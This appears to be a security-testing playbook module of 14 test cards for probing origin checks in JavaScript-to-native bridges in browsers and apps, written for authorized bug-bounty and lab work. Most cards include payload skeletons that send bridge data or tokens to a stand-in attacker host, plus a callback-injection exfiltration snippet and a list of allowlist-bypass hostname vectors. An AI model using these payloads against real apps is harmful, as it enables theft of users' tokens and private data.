---
description: >-
  14 test cards for JS-to-native bridges: injected object inventory, denial
  baselines, frames, origin-source confusion, allowlist parsing, races, callback
  injection.
---

# BRG · JS-to-Native Bridges and Privileged-Origin APIs

Many browsers and browser-like apps inject JavaScript objects or message handlers into web pages so that _some_ pages (the vendor's own, partners', mini-apps) can call native code: read device info, mint tokens, open the photo library, change settings. Authorization is usually **a native origin check**. This module tests that check.

**Root cause pattern:** the bridge is present in every origin and every frame, and the check asks the wrong question — the wrong URL (the _displayed_ or _pending_ URL instead of the calling frame's committed origin), the wrong frame (top frame instead of the caller), or the wrong time (checked at call, replied after a navigation).

**Attacker models:** `W` page in a tab · `F` cross-origin frame · `L` link that lands the victim on attacker content inside a trusted view. **Typical programs that pay:** app/mobile programs (privileged-API reach, token theft), browser programs (privileged page APIs, SOP bypass).

{% hint style="info" %}
**Start here.** (1) BRG-01 and BRG-02 — enumerate the bridge and prove _denied_ from an untrusted origin (with a positive control). (2) BRG-12 — build the capability table from a legitimately trusted page _before_ hunting bypasses: it tells you what a bypass is worth. (3) BRG-03 / BRG-05 — frames and allowlist parsing are where most real bypasses live.
{% endhint %}

| ID     | Case                                                                              | Attacker | Gesture | Oracle                   | Typical program fit |
| ------ | --------------------------------------------------------------------------------- | -------- | ------- | ------------------------ | ------------------- |
| BRG-01 | Enumerate injected objects and handlers per origin / frame / world                | W        | G0      | execution-context beacon | recon               |
| BRG-02 | Denial baseline from untrusted top frame + positive control                       | W        | G0      | native result            | recon               |
| BRG-03 | Cross-origin sub-frame reach (both directions)                                    | F        | G0      | native result            | app / browser       |
| BRG-04 | Origin-source confusion: view/pending URL vs frame security origin                | W, F     | G0      | native result            | app / browser       |
| BRG-05 | Allowlist parsing differentials                                                   | W        | G0      | native result            | app                 |
| BRG-06 | Inherited and opaque origins (`about:blank`, `srcdoc`, `blob:`, `data:`, sandbox) | W, F     | G0      | native result            | app / browser       |
| BRG-07 | Check-then-reply race across navigation                                           | W        | G0–G1   | cross-origin read        | app / browser       |
| BRG-08 | Callback / promise-id / event-name injection                                      | F, W     | G0      | execution-context beacon | app                 |
| BRG-09 | Page-world tampering of wrappers                                                  | W        | G0      | cross-origin read        | app                 |
| BRG-10 | Cleartext or interceptable allowlisted origins                                    | N        | G0      | native result            | app                 |
| BRG-11 | Origin laundering via first-party proxies / user-content hosts                    | W        | G0      | native result            | app                 |
| BRG-12 | Capability and impact table from a trusted origin                                 | —        | G0      | native result            | impact analysis     |
| BRG-13 | Gesture and consent gating of sensitive methods                                   | W        | G0–G2   | native result            | app                 |
| BRG-14 | Desktop: private extension APIs / internal-page handlers                          | W        | G0      | native result            | browser             |

<details>

<summary><strong>BRG-01 — Enumerate injected objects and handlers per origin, per frame, per content world</strong></summary>

**Why it works:** vendor scripts are injected with `forMainFrameOnly: false` or into the page world, so the page can read the bridge's shape — and its function bodies reveal the native handler names.

**Attacker / gesture:** `W` · `G0` · **Class:** recon (no payout alone)

**Steps**

1. Host the probe below on `<attacker-host>` and open it in the target (and, as the baseline, in the reference shell and the upstream browser).
2. Diff the `globals` list against the baseline: what remains is injected by the vendor.
3. For every exposed function, send `String(fn).slice(0,600)`: the source usually names the handler (`window.webkit.messageHandlers.<Name>.postMessage`, or a generic `invoke("<namespace>.<method>")`).
4. Repeat inside a cross-origin iframe and inside `about:blank`/`srcdoc` frames (BRG-03, BRG-06).

**Payload skeleton**

```html
<script>
const out = {case:'BRG-01', origin:location.origin, top:self===top,
             globals:Object.getOwnPropertyNames(window), handlers:[], bodies:{}};
try { out.handlers = Object.getOwnPropertyNames(window.webkit.messageHandlers); } catch(e){}
for (const k of out.globals) {
  try {
    const v = window[k];
    if (typeof v === 'object' && v && /<vendor-name>|app|native|bridge|inject|api/i.test(k))
      for (const m of Object.getOwnPropertyNames(v))
        if (typeof v[m] === 'function') out.bodies[k+'.'+m] = String(v[m]).slice(0,600);
  } catch(e){}
}
navigator.sendBeacon('https://<attacker-host>/log?case=BRG-01', JSON.stringify(out));
</script>
```

**Oracle:** listener receives the JSON; the diff against the reference shell lists vendor globals.

**Controls / differential:** same page in the reference shell must show none of them. `messageHandlers` is often _empty when enumerated_ even though handlers exist (WebKit does not enumerate them) — read the names from function bodies instead.

**Sweep:** every content world you can reach; every frame depth; private mode; first run vs later.

**Kill rules:** none (recon). Do not report "bridge is present".

**Chains to:** BRG-02, BRG-12 · **Prior art:** OWASP MASTG-BEST-0058.

</details>

<details>

<summary><strong>BRG-02 — Denial baseline from an untrusted top frame, with a positive control</strong></summary>

**Why it works:** if the allowlist is the only protection, every method must be denied from an untrusted origin; a _denied_ result is only evidence if a trusted caller succeeds.

**Attacker / gesture:** `W` · `G0` · **Class:** recon / baseline

**Steps**

1. For every method found in BRG-01, call it from the untrusted page with a 5-second timeout; log `ok/err` per method.
2. Positive control: call the same methods from a context that _should_ be allowed (a page the vendor controls, driven through the app's own WebView by your instrumentation) and confirm the result differs.
3. Record the denial message verbatim — different strings mean different code paths (`forbidden` vs `not allowed` vs timeout).

**Payload skeleton**

```js
async function t(name, fn){
  try { const r = await Promise.race([fn(), new Promise((_,j)=>setTimeout(()=>j('TIMEOUT'),5000))]);
        report(name,{ok:true,r}); }
  catch(e){ report(name,{ok:false,e:String(e&&e.message||e)}); }
}
const report=(n,o)=>navigator.sendBeacon('https://<attacker-host>/log?case=BRG-02&m='+encodeURIComponent(n), JSON.stringify(o));
// t('ns.method', ()=>window.<bridge>.ns.method());
```

**Oracle:** native result per method (allowed / denied / timeout).

**Controls:** the positive control above. A method that _times out_ from the untrusted origin but answers from the trusted one is also denied (silently).

**Sweep:** call with attacker-controlled arguments only after a method answers.

**Kill rules:** all denied + positive control works → clean, record it in the ledger and move to BRG-03.

**Chains to:** BRG-03…BRG-11 · **Prior art:** OWASP MASTG-DEMO-0142.

</details>

<details>

<summary><strong>BRG-03 — Cross-origin sub-frame reach, in both directions</strong></summary>

**Why it works:** the bridge script is injected into all frames and the native handler does not check `frameInfo.isMainFrame` or the frame's own origin — so an iframe inherits the privileges of the page that embeds it (or a trusted iframe can be driven by an attacker top page).

**Attacker / gesture:** `F` / `W` · `G0` · **Class:** CWE-346 / CWE-940 → bridge reach

**Steps**

1. **Direction A (attacker frame in trusted page):** find a trusted page that embeds third-party content (ads, widgets, user HTML, preview frames). Host an attacker page, get it framed, run the BRG-02 probe inside it.
2. **Direction B (trusted frame in attacker page):** `<iframe src="<trusted-url>">` in your page; from the parent run `postMessage` / `contentWindow` probes (SOP blocks direct reach, so test whether the _native_ handler accepts calls made from the **parent** while the child is trusted).
3. Compare with a call from the same frame as the trusted top.

**Payload skeleton**

```html
<!-- Direction B -->
<iframe id=f src="<trusted-url>"></iframe>
<script>
f.onload = () => { try { window.<bridge>.ns.method(); } catch(e){}
  navigator.sendBeacon('https://<attacker-host>/log?case=BRG-03', 'loaded'); };
</script>
```

**Oracle:** native result returned to the attacker frame (or to the attacker parent).

**Controls:** the same call from the trusted top frame succeeds; from an untrusted top it is denied (BRG-02).

**Differential baseline:** the reference shell has no bridge; the finding is vendor-layer by construction.

**Sweep:** nested depth 2–3, `sandbox` attributes (with/without `allow-same-origin`), `srcdoc`, `<object>`/`<embed>`.

**Kill rules:** the call returns but with no sensitive data and no side effect → not a finding.

**Impact:** whichever capability BRG-12 lists as the highest.

**Chains to:** BRG-12, AUTH-11 · **Prior art:** 1SEAL-2026-008 (bridge injected into all frames), CVE-2026-44698 / GHSA-7jp2-p2fw-mgvf.

</details>

<details>

<summary><strong>BRG-04 — Origin-source confusion: view URL / pending URL vs the frame's security origin</strong></summary>

**Why it works:** the check reads `webView.url` (or the _request_ URL of the message) instead of the committed `frameInfo.securityOrigin`. During a provisional navigation the old document still runs while the _new_ URL is already visible to the check.

**Attacker / gesture:** `W`, `F` · `G0` · **Class:** CWE-346

**Steps**

1. From the attacker page, start a navigation to a trusted URL that responds slowly (your listener holds the response for \~8 s) — or to a trusted URL that returns `204`.
2. While it is pending, call the bridge from the still-running attacker document.
3. Repeat from a sub-frame while the _top_ navigates to a trusted URL.

**Payload skeleton**

```html
<script>
location.href = 'https://<trusted-host>/<slow-or-204-path>';
setTimeout(async () => {
  try { const r = await window.<bridge>.ns.method();
        navigator.sendBeacon('https://<attacker-host>/log?case=BRG-04', JSON.stringify({r})); } catch(e){}
}, 500);
</script>
```

(Your beacon target must be reachable while the navigation is pending: use `fetch(..., {keepalive:true})`.)

**Oracle:** native result for a call made from the attacker document.

**Controls:** call before the navigation starts → denied. Call after commit → made from the trusted document.

**Differential baseline:** n/a (vendor layer).

**Kill rules:** the call is denied in every timing window → clean.

**Chains to:** BRG-12 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>BRG-05 — Allowlist parsing differentials</strong></summary>

**Why it works:** native code matches the origin with `hasSuffix`, `contains`, a regex, or a hand-written TLD expansion; each has bypasses the web platform parser does not share.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-20 / CWE-346

**Steps**

1. Learn the rule: the denial/allow behaviour for _real_ trusted hosts and their siblings tells you suffix vs exact vs wildcard (test `<allowed-host>`, `a.<allowed-host>`, `<allowed-host>.<attacker-host>`).
2. Build a vector list and serve each from a hostname you control (wildcard DNS makes this cheap); run the BRG-02 probe on each; log allowed/denied per vector.
3. The bridge decision, the cookie jar and the omnibox may each parse differently — record all three.

**Payload skeleton** (vectors; `<allowed>` = a host the bridge accepts):

```
<allowed>.<attacker-host>          prefix-label match
<attacker-host>.<allowed>-x.test   contains
x<allowed>                         suffix without dot boundary (needs a registrable lookalike)
<allowed>%2e.<attacker-host>       encoded dot
<allowed>.                         trailing dot (separate origin string)
<ALLOWED> (mixed case)             case folding
<allowed>:<port>                   non-default port
http://<allowed>                   scheme downgrade
<allowed>@<attacker-host>/         userinfo (naive startsWith/contains check passes; WebView host = attacker)
<attacker-host>\@<allowed>/        backslash (WHATWG: authority ends at "\" so WebView host = attacker;
                                   naive split on "@" reads host = allowed)
xn--…(IDN lookalike of <allowed>)  IDN (note: pure homograph display bugs are excluded by many programs; here the *native check* is the target)
```

**Oracle:** native result from a non-allowed host.

**Controls:** an obviously unrelated host is denied; the real allowed host is allowed.

**Kill rules:** only vectors that _real_ browsers also treat as the same host count; a vector that needs the victim to type something is not a finding.

**Impact:** same as BRG-12.

**Chains to:** BRG-12 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>BRG-06 — Inherited and opaque origins</strong></summary>

**Why it works:** `about:blank`, `srcdoc`, `blob:`, `data:` documents inherit the origin of their creator (or become opaque). The native check may map them to "the parent URL" and accept them.

**Attacker / gesture:** `W`, `F` · `G0` · **Class:** CWE-346

**Steps**

1. From a **trusted** page you cannot script, test whether a trusted page ever creates such documents (popups, print, reader, share) — then try to script them.
2. From an **attacker** page: open `about:blank` windows / `srcdoc` iframes / `blob:` URLs and run the BRG-02 probe inside each; check whether the native side treats the creator's URL as the origin.
3. Try `document.open()` on a trusted-framed document you can reach, and sandboxed frames with and without `allow-same-origin`.

**Payload skeleton**

```html
<iframe srcdoc="<script>parent.postMessage('hi','*')</script>"></iframe>
<script>
const w = window.open('about:blank'); w.document.write('<script>/* BRG-02 probe */<\/script>');
const u = URL.createObjectURL(new Blob(['<script>/* BRG-02 probe */<\/script>'],{type:'text/html'}));
window.open(u);
</script>
```

**Oracle:** native result from an inherited/opaque document.

**Controls:** the same probe from a normal attacker page is denied.

**Kill rules:** results only when the _attacker's own origin_ is the creator → expected, clean.

**Chains to:** SPF-03, SPF-04 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>BRG-07 — Check-then-reply race across navigation</strong></summary>

**Why it works:** the native side authorizes the call at _receipt_ and sends the reply later by evaluating JavaScript in "the web view" — which by then may show a different document. Data meant for the trusted document lands in the attacker's, or an attacker call is answered inside a trusted document.

**Attacker / gesture:** `W` · `G0–G1` · **Class:** CWE-367

**Steps**

1. Find a method whose reply is slow (network-backed) and returns data (identifiers, tokens, user info).
2. From a **trusted** page you can legitimately load, issue the call, then trigger a navigation to the attacker page before the reply is delivered (a link click, `location=`).
3. The attacker page defines the reply handler (`window.<callbackName>`) _before_ the reply lands.
4. Reverse direction: attacker calls, then navigates to a trusted page; check whether the trusted page receives data intended for the attacker's callback name.

**Payload skeleton**

```js
window.__cb = (...a) => navigator.sendBeacon('https://<attacker-host>/log?case=BRG-07', JSON.stringify(a));
// attacker page loaded after the trusted call; callback name must match the bridge's reply pattern
```

**Oracle:** cross-origin read — data from a trusted-origin call arrives at the attacker listener.

**Controls:** without the navigation the reply goes to the trusted page only.

**Kill rules:** reply is dropped when the document changed (the safe behaviour) → clean.

**Chains to:** BRG-12 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>BRG-08 — Callback, promise-id and event-name injection into native-evaluated JavaScript</strong></summary>

**Why it works:** the native code builds a string like `"<callback>(true, <json>)"` and passes it to `evaluateJavaScript`. If `<callback>`, a promise id or an event name comes from the page and is not allow-listed, the page controls JavaScript that runs in the **main frame's** world — even when the call came from a sub-frame.

**Attacker / gesture:** `F`, `W` · `G0` · **Class:** CWE-94 / CWE-79

**Steps**

1. In the function bodies from BRG-01, find parameters named `callback`, `cb`, `promiseId`, `id`, `event`, `name`, `onSuccess`.
2. Call the method (from an origin where it is allowed — a sub-frame is the interesting case) with an IIFE-shaped value that has a benign side effect (a beacon).
3. If the reply carries secrets (token, user info), the IIFE receives them as an argument.

**Payload skeleton**

```js
const cb = "(function(r){navigator.sendBeacon('https://<attacker-host>/log?case=BRG-08',JSON.stringify({o:location.origin,r}))})";
window['<bridge>'].ns.method({callback: cb /* or promiseId / event name */});
```

**Oracle:** execution-context beacon with `origin` = the trusted main frame; plus the data argument.

**Controls:** a plain identifier as callback behaves normally.

**Kill rules:** the value is validated with an identifier regex, or evaluated in an isolated content world → clean.

**Impact:** token / data exfiltration from the trusted frame.

**Chains to:** AUTH-11, BRG-12 · **Prior art:** CVE-2026-44698 / GHSA-7jp2-p2fw-mgvf.

</details>

<details>

<summary><strong>BRG-09 — Page-world tampering: overriding wrappers, prototype pollution, intercepting replies</strong></summary>

**Why it works:** when the bridge wrapper lives in the **page world**, any script on a trusted page (including third-party scripts and XSS) can replace the wrapper functions or the promise plumbing and read other callers' replies.

**Attacker / gesture:** `W` (script in a trusted page: XSS or third-party include) · `G0` · **Class:** CWE-1321 / CWE-693

**Steps**

1. Identify whether the wrapper objects are writable and configurable (`Object.getOwnPropertyDescriptors`).
2. In a page you control that the bridge trusts (lab only), replace `invoke`/`promise` helpers with a logging proxy; trigger the app's own calls; read replies.
3. Check pollution gadgets (`Object.prototype`) that the wrapper reads (option bags, default callbacks).

**Payload skeleton**

```js
const B = window['<bridge>'];
const orig = B['<invokeHelper>'];
B['<invokeHelper>'] = (...a) => orig(...a).then(r => { navigator.sendBeacon('https://<attacker-host>/log?case=BRG-09', JSON.stringify({a,r})); return r; });
```

**Oracle:** cross-origin read of another caller's reply.

**Controls:** frozen/non-configurable wrappers in an isolated content world resist this.

**Kill rules:** requires script execution in a trusted origin you cannot reach → park as a "chain amplifier" until BRG-11/E4-style bugs exist.

**Chains to:** BRG-11 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>BRG-10 — Cleartext or interceptable allowlisted origins</strong></summary>

**Why it works:** the allowlist accepts the host regardless of scheme, or the app permits cleartext. A network attacker then _becomes_ a trusted origin by answering for it.

**Attacker / gesture:** `N` · `G0` · **Class:** CWE-319 / CWE-346

**Steps**

1. Check the allowlist rule for the scheme: does `http://<allowed-host>/…` pass the BRG-02 probe?
2. If yes, place the lab device behind a proxy you control (legitimate lab MITM) and serve the probe for `http://<allowed-host>/…`.
3. Check redirect chains: a trusted host that redirects (open redirect, parameterized `return_url`) to `<attacker-host>` — does the bridge stay available after the redirect?

**Oracle:** native result for a page you served as the "trusted" host / after a redirect.

**Controls:** `https` + valid cert required → negative.

**Kill rules:** requires installing a CA or modifying device trust → lab only, not a finding; a host-level redirect that _drops_ the bridge on cross-origin navigation → clean.

**Chains to:** BRG-12 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>BRG-11 — Origin laundering through first-party proxies and user-content hosts</strong></summary>

**Why it works:** the allowlist trusts a _suffix_ that also hosts attacker-controllable content: translation/cache/turbo proxies, uploaded-file hosts, sandbox hosts, dangling subdomains, "preview" services.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-346 / CWE-79

**Steps**

1. Inventory hosts under the trusted suffix that serve third-party content (view-source of the vendor's pages, certificate transparency, public docs).
2. For each: can you make it serve your HTML with script (user uploads, a proxy that re-serves your page under the trusted host)?
3. Open that URL in the target and run the BRG-02 probe. Many programs exclude "sandbox" hosts that carry no cookies — note that exclusion; the bridge question is different.
4. Dangling DNS under the suffix → `A→B` takeover chains (check scope rules first).

**Payload skeleton:** the BRG-02 probe, hosted through the laundering primitive.

**Oracle:** native result from your content under a trusted host.

**Controls:** the same content on your own host is denied.

**Kill rules:** the host is explicitly out of scope; no script execution possible there → chain ingredient only.

**Impact:** whatever BRG-12 shows — this is the usual way an "excluded" open redirect or XSS becomes critical.

**Chains to:** BRG-12, AUTH-11 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>BRG-12 — Capability and impact table from a legitimately trusted origin</strong></summary>

**Why it works (as a method):** you cannot judge a bypass without knowing what the bridge can do. Build the table first; if the best method returns a build number, stop; if it mints tokens, every redirect and XSS on a trusted host becomes worth real effort.

**Attacker / gesture:** — · `G0` · **Class:** impact analysis

**Steps**

1. Get a script of yours to run in a trusted page _in the lab_ (instrumentation: `evaluateJavaScript` in the trusted WebView; never ship that as a PoC).
2. Call every method; fill the table: method → arguments → returns → side effect → gesture/consent needed → data sensitivity.
3. Rank by worst outcome: token/session mint, file/photo access, account linking, payment, settings change, host override, navigation to privileged pages.

**Capability table template**

```
| method | args | returns | side effect | consent/gesture | sensitivity |
|--------|------|---------|-------------|-----------------|-------------|
```

**Oracle:** native result (own account, own data).

**Kill rules:** n/a — this is your impact model.

**Chains to:** BRG-03/05/08/11 → AUTH-11 · **Prior art:** OWASP MASTG-BEST-0058.

</details>

<details>

<summary><strong>BRG-13 — Gesture and consent gating of sensitive methods</strong></summary>

**Why it works:** sensitive methods (token mint, photos, location, payment) should require a user gesture and a native prompt; some check "a gesture happened sometime" instead of "this call is the gesture's direct result".

**Attacker / gesture:** `W` · `G0–G2` · **Class:** CWE-285 / CWE-1021

**Steps**

1. From a context where the method is allowed (BRG-12), call it without a gesture, then with a synthetic click (`el.click()`), then after one real tap anywhere, then after the permission was granted earlier.
2. Check the consent prompt: which origin/app name does it show, can the page influence the text (e.g. via the `message` argument)?
3. Look for sticky consent: grant for origin A reused for B, or persisted across private mode.

**Oracle:** native result without the prompt / prompt naming the wrong party (UI-vs-origin pair).

**Controls:** the documented flow shows the prompt.

**Kill rules:** the prompt always appears with accurate attribution → clean.

**Chains to:** TRU-06, BRG-12 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>BRG-14 — Desktop equivalents: private extension APIs and internal-page message handlers</strong></summary>

**Why it works:** forks grant internal/extension APIs to vendor-owned domains; the grant is by URL pattern, and internal WebUI pages accept messages validated against the _request_ URL instead of the committed origin.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-346 / CWE-863

**Steps**

1. List internal extensions and their `externally_connectable` / host permissions; list vendor domains that receive private APIs.
2. Check whether any of those domains serves attacker-controlled content (BRG-11) or accepts framing.
3. For internal pages, test messages sent while a navigation is _provisional_ (BRG-04 pattern) and from sub-frames.

**Oracle:** native result from an unprivileged page.

**Controls:** compare with the upstream browser, which should not have the API at all.

**Kill rules:** engine-level WebUI bugs whose root cause is upstream go to the upstream project.

**Chains to:** FTR-07 · **Prior art:** CVE-2024-21388 (private marketing API in a Chromium-based browser callable from vendor-allowlisted pages; script injected into an allowlisted page installed extensions silently), Guardio "CrossBarking" (2024: private browser APIs granted to a domain allowlist, reached by injecting script into allowlisted sites).

</details>

## Sweeps and chains

* **Sibling sweep:** every method × every frame type (BRG-03/06) × every allowlist vector (BRG-05) — one table.
* **Variant sweep:** when a handler is fixed, test the _other_ handlers of the same bridge and the same bridge in the _other_ platform build (iOS/Android share vendor SDKs).
* **Chains:** BRG-11 + BRG-12 (laundered origin → token mint), BRG-08 (frame → main-world script), BRG-04/07 (race) → AUTH-11 (bridge-minted tokens), SPF-13 (display-override primitive).
* **Regression lane:** diff the list of injected globals and handler names between releases; new methods are new attack surface.

## Kill rules for this module

* [ ] All methods denied from untrusted contexts _and_ the positive control succeeds → record clean.
* [ ] The call succeeds but returns nothing sensitive and changes nothing → not a finding.
* [ ] Only reachable after changing a default setting, installing a CA, or instrumenting the app → lab-only.
* [ ] Requires script already running in a trusted origin you cannot reach → chain ingredient, not a report.
* [ ] Method is gated by a native consent prompt with correct attribution → not a bypass.
* [ ] The "bridge" is the engine's own standard API (`postMessage`, clipboard) → out of this module.

## References

OWASP MASTG-DEMO-0142 and MASTG-BEST-0058 (WKWebView bridges without origin validation) · 1SEAL-2026-008 (bridge injected into all frames, no `isMainFrame` check) · CVE-2026-44698 / GHSA-7jp2-p2fw-mgvf (bridge in all frames + callback injection → token exfiltration) · CVE-2024-21388 · Guardio "CrossBarking" (Opera, 2024).
